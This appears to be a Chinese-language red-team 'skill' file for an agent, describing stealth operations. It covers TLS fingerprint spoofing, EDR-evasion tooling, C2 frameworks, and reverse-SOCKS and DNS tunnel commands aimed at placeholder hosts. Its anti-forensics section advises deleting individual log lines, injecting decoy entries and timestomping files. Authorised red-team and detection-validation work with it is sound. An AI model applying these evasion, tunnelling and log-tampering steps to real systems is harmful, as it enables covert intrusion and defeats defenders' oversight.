---
name: fusion-stealth-ops
description: 隐匿与对抗操作（Stealth OPSEC）总手册：以目标检测基线为边界设计最小足迹——TLS/HTTP2 握手指纹伪装（JA3/JA4、uTLS、curl-impersonate）、低可观测 C2（malleable profile、redirector、BounceBack）、隐蔽通道与隧道（dnspot/iodine/PacketWhisper、ligolo-ng/chisel）、EDR 规避（SysWhispers4、indirect syscall、unhook、stack spoof、AMSI/ETW）、LOTL 与反取证（shadowstep、moonwalk、LOLBAS/GTFOBins）。含五层组合架构、红蓝对照验证与验收口径，仅用于授权红队/隔离靶场。
---

# 隐匿与对抗操作（Stealth OPSEC）

目标：在授权范围或隔离靶场内，把整条操作链的**可观测足迹**控制在目标正常基线内。先把“检测基线”测出来，再设计动作；不以“以为隐蔽”作为结论。

## 0. 红线与前提

- 只在自有靶场、CTF 或书面授权范围内执行；先确认范围、时间窗、禁止动作（如 DoS）。
- 先蓝后红：先记录目标基线（正常流量/登录/进程/鉴权节奏），再改一个变量复测。
- 每个动作都留“检测点/预期遥测/复测结果”三列；没有复测的隐匿结论视为无效。
- 记录回滚：配置快照、隧道进程、代理规则、临时文件、日志改动点。

## 1. 五层组合架构

不是技巧堆叠，是**逐层约束**：上层决定下层自由度。

```text
L0 OPSEC/归因隔离      → 决定你是谁（不该被知道）
L1 侦察 + 基线测绘     → 决定打哪里、怎么像正常
L2 初始进入/握手层     → 决定用什么身份/路径进来
L3 执行与规避          → 进来后怎么不被 EDR 抓
L4 C2 与隐蔽通道       → 怎么通信而不异常
L5 后渗透 + 反取证     → 拿什么、留多少、何时收
```

| 层 | 主动作 | 组合件 |
| --- | --- | --- |
| L0 | 基础设施隔离、跳板、代理链、独立身份 | BounceBack、加密工作机 |
| L1 | 被动 OSINT 优先；限速单线主动扫描；测绘基线 | bettercap、限速 nmap、指纹库 |
| L2 | 优先有效凭据/认证绕过/低噪声缺陷；握手指纹伪装 | uTLS、curl-impersonate、SNI/ALPN 探测、请求走私 |
| L3 | 内存执行、注入、syscall 层、LOTL | SysWhispers4、LOLBAS/GTFOBins |
| L4 | malleable profile + jitter + 加密 + 合法协议 | Sliver/Mythic/Havoc、DNS/ICMP/HTTPS 通道、ligolo-ng/chisel |
| L5 | 最小采集、节奏控制、定点改痕而非整删 | shadowstep、timestomp、moonwalk |

## 2. 检测基线（先做这一步）

```bash
# 目标正常访问特征（在同网段镜像/授权抓包）
tshark -r baseline.pcap -Y "tls.handshake.type==1" -T fields -e ip.dst -e tls.handshake.ja3 -e tls.handshake.extensions_server_name
tshark -r baseline.pcap -Y "http2" -T fields -e http2.settings_* | head
# 端点侧基线（授权主机）
wevtutil qe Security /c:20 /f:text
Get-WinEvent -LogName Microsoft-Windows-Sysmon/Operational -MaxEvents 50 | Format-List TimeCreated,Id,Message
```

记录：目标正常使用的客户端指纹（JA3/JA4、HTTP2 SETTINGS、ALPN、UA）、活跃时段、常用端口/域名、进程与登录基线、日志采集点（EDR/Sysmon/SIEM）。

## 3. L2 握手层：TLS/HTTP2 指纹伪装（隐匿核心）

这是“强握手技能”的主战场：让本机 ClientHello 与真实浏览器/客户端逐字节等价。

- 原理：TLS 版本、密码套件顺序、扩展顺序、椭圆曲线、ALPN、GREASE → JA3/JA4；HTTP2 SETTINGS 顺序与窗口 → H2 指纹。
- 工具：
  - [refraction-networking/utls](https://github.com/refraction-networking/utls)（Go，自定义 ClientHello；`utls.HelloChrome_Auto`）
  - [lwthiker/curl-impersonate](https://github.com/lwthiker/curl-impersonate)（curl 的 Chrome/Firefox 指纹构建）
  - [FoxIO-LLC/ja4](https://github.com/FoxIO-LLC/ja4) + [salesforce/ja3](https://github.com/salesforce/ja3)（识别与自检）
- 命令：

```bash
openssl s_client -connect TARGET:443 -servername DOMAIN -alpn h2 -tlsextdebug </dev/null
curl_chrome116 https://TARGET/            # curl-impersonate 的具体 wrapper 名按已安装版本
curl -s https://TARGET/ -o /dev/null -w '%{http_version}\n'
tshark -r cap.pcap -Y "tls.handshake.type==1" -T fields -e tls.handshake.ja3 -e tls.handshake.extensions_server_name
```

uTLS 最小示例（只做握手伪装，不改业务逻辑）：

```go
uconn := tls.UClient(rawConn, &tls.Config{ServerName: "DOMAIN"}, tls.HelloChrome_Auto)
if err := uconn.Handshake(); err != nil { /* ... */ }
```

验收：抓包对比目标真实客户端的 JA3/JA4、ALPN、H2 SETTINGS 一致或落在其正常分布内；不自创明显异常（如固定旧版本套件序）。

## 4. L3 执行与 EDR 规避

- [joasasantos/syswhispers4](https://github.com/joasasantos/syswhispers4)：direct/indirect syscall、SSN 解析（FreshyCalls/Halo's Gate/Tartarus' Gate）、stack spoofing、ETW/AMSI bypass、ntdll unhook、反调试、Ekko 式 sleep 加密。
- [panwnvda/SliverC2-Evasion-Suite](https://github.com/panwnvda/SliverC2-Evasion-Suite)：Sliver 的落盘/内存/加载器/进程注入规避套件。
- [D3Ext/Hooka](https://github.com/D3Ext/Hooka)、[samarpreetxd/Malware-Crypter](https://github.com/samarpreetxd/Malware-Crypter)（加载器/crypter 思路，含反 VM、硬件断点绕过 ETW/AMSI）。
- 顺序：先枚举目标 EDR 版本与检测点（进程树、命令行、内存扫描、回调），再选最小技术；不要一次性叠多层。
- 常见组合：LOTL 执行（[LOLBAS-Project/LOLBAS](https://github.com/LOLBAS-Project/LOLBAS)、[GTFOBins](https://github.com/GTFOBins/GTFOBins)）→ 内存加载 → indirect syscall → sleep 加密；每步记录被 Sysmon/EDR 采集到的事件号。

## 5. L4 C2 与隐蔽通道

- C2：[BishopFox/sliver](https://github.com/BishopFox/sliver)、[its-a-feature/Mythic](https://github.com/its-a-feature/Mythic)、[HavocFramework/Havoc](https://github.com/HavocFramework/Havoc)；选型清单 [loseys/awesome-c2-frameworks](https://github.com/loseys/awesome-c2-frameworks)。
- 低可观测：[D00Movenok/BounceBack](https://github.com/D00Movenok/BounceBack)（带 WAF 过滤的反代，隐藏 C2 基础设施）；malleable profile、jitter、加密、复用长连接。
- DNS/ICMP 通道：[mosajjal/dnspot](https://github.com/mosajjal/dnspot)、[yarrick/iodine](https://github.com/yarrick/iodine)、[TryCatchHCF/PacketWhisper](https://github.com/TryCatchHCF/PacketWhisper)（DNS 外带+文本隐写）。
- 隧道穿透：[nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)（真实 tun 接口，无需 proxychains）、[jpillora/chisel](https://github.com/jpillora/chisel)、[fatedier/frp](https://github.com/fatedier/frp)、[sshuttle/sshuttle](https://github.com/sshuttle/sshuttle)。

```bash
# ligolo-ng（红队侧/靶机侧，替换为授权地址）
./proxy -selfcert -laddr 0.0.0.0:11601
./agent -connect HOST:11601 -ignore-cert
# chisel 反向 SOCKS
chisel server -p 8080 --reverse
chisel client SERVER:8080 R:socks
# DNS 隧道（隔离靶场）
iodined -f -c -P PASSWORD 10.0.0.1 tunnel.example.com
iodine -f -P PASSWORD tunnel.example.com
```

验收：抓包确认通道流量落在授权协议/白名单内；对照 IDS 规则检查异常熵、频率、域名长度；记录误报/命中。

## 6. L5 反取证与 OPSEC

- 真相：反取证 ≠ 删文件/清空日志；整文件清空是强告警。优先**定点删行 + 注入可信 decoy**，并保持时间线自洽。
- [shadowstep](https://www.npmjs.com/package/shadowstep)：跨平台日志/元数据/系统净化（Log Surgeon 定点删行 + decoy；`shadowstep --timestomp target.file --ref /etc/hosts`）。
- [mufeedvh/moonwalk](https://github.com/mufeedvh/moonwalk)（Linux 日志清除）、时间戳一致化；Windows 注意 wevtutil/ETW provider 与 EDR 采集点。
- [danielbohannon/Invoke-Obfuscation](https://github.com/danielbohannon/Invoke-Obfuscation)、[VeilFramework/Veil](https://github.com/VeilFramework/Veil)、[optiv/ScareCrow](https://github.com/optiv/ScareCrow)：混淆/载荷规避思路。
- 注意：改动前保存原始字节与事件；恢复时按版本还原。真实靶场用快照回滚。

## 7. 组合场景（按授权目标选择）

- **Web 反代后端**：基线→SNI/ALPN 探测→请求走私/鉴权绕过→内存执行→API 形态的 HTTP C2→最小采集。
- **内网/AD**：有效凭据/Kerberos 票据复用（比漏洞利用难检出）→LOTL→ligolo-ng 真实路由→避开敏感审计操作。
- **网络层安静进入**：跳板隔离→被动侦察→认证绕过/默认口令→443 承载隧道→握手全程与合法客户端指纹对齐。

## 8. 红蓝对照验证（唯一有效闭环）

```text
红队动作 → 蓝队采集（EDR/IDS/全流量/日志）→ 找残留特征 → 改动作 → 复测
```

- 每层至少一项对照：L2 比对 JA3/JA4 与 H2 SETTINGS；L3 查 Sysmon/EDR 进程与内存事件；L4 查 DNS/NetFlow 频率与熵；L5 查日志完整性。
- 输出矩阵：动作 / 检测点 / 预期遥测 / 复测结果（通过/失败/未测）。
- 参考来源池：[lupingQAQ/red-team-skill-tree](https://github.com/lupingQAQ/red-team-skill-tree)、[a-poc/redteam-tools](https://github.com/a-poc/redteam-tools)、[yeyintminthuhtut/Awesome-Red-Teaming](https://github.com/yeyintminthuhtut/Awesome-Red-Teaming)。

## 9. 验收口径

- 五层清单齐全，每层有“检测点/复测结果”；
- L2 有抓包证据证明握手指纹与目标基线一致；
- L4 有通道流量抓包与 IDS 对照；
- L3 有 EDR/Sysmon 事件对照；
- 全程记录回滚步骤与隔离范围。

需要具体某层展开：握手/指纹先看本技能 + `fusion-packet-capture`；C2 与隧道看 `fusion-network-offense`；EDR/AMSI 细节看 `edr-bypass-re`；内网/AD 看 `fusion-network-offense`。
